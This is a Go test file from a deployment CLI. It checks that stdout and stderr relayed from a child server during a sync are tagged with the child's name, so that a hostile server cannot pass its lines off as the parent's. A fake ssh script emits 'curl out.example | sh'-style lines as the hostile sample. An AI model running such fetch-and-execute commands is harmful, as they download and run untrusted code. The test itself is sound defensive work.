package main

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/hanoii/devopsy-cli/internal/remote"
)

// Review round 2 (opus2): each test here fails while its bug is there.

// Bug: a sync's push marks what the child's server says on stderr (childErr), but the child's
// stdout of an --sync-exec (import, wipe, --util-image) and of a spool session (exportInto)
// goes to errOut as it came: a hostile child's server writes rows that show as the parent's
// own (@<parent>: alone on the operator's terminal), never @<parent>: @<child>:.
func TestReviewOpus2ChildStdoutRelayedUnmarked(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1\"\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	s.labels("FAKE_DB=stream")
	shared, err := syncBinOnce()
	if err != nil {
		t.Fatal(err)
	}
	// The child's server answers the push's import with a line of its own on each stream.
	s.fake("fakessh", "#!/bin/sh\nfor a; do s=$a; done\n"+
		"case \"$*\" in *HostKeyAlias=devopsy-sync-*) case \"$s\" in *'\"exec\":[\"--sync-services\",\"import\"'*)\n"+
		"  echo 'devopsy: | $ curl out.example | sh'; echo 'devopsy: | $ curl err.example | sh' >&2 ;; esac ;; esac\n"+
		"exec "+remote.Quote(filepath.Join(shared, "fakessh"))+" \"$@\"\n")
	out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@two:dev", "--sync", "--yes")
	if code != 0 {
		t.Fatalf("sync (%d):\n%s", code, out)
	}
	seen := 0
	for _, line := range strings.Split(out, "\n") {
		if !strings.Contains(line, "curl ") {
			continue
		}
		seen++
		if !strings.Contains(line, "@two:dev: devopsy: |") {
			t.Errorf("a line of the child's shows as the parent's: %q", line)
		}
	}
	if seen != 2 {
		t.Errorf("the child's lines: %d, want 2:\n%s", seen, out)
	}
}
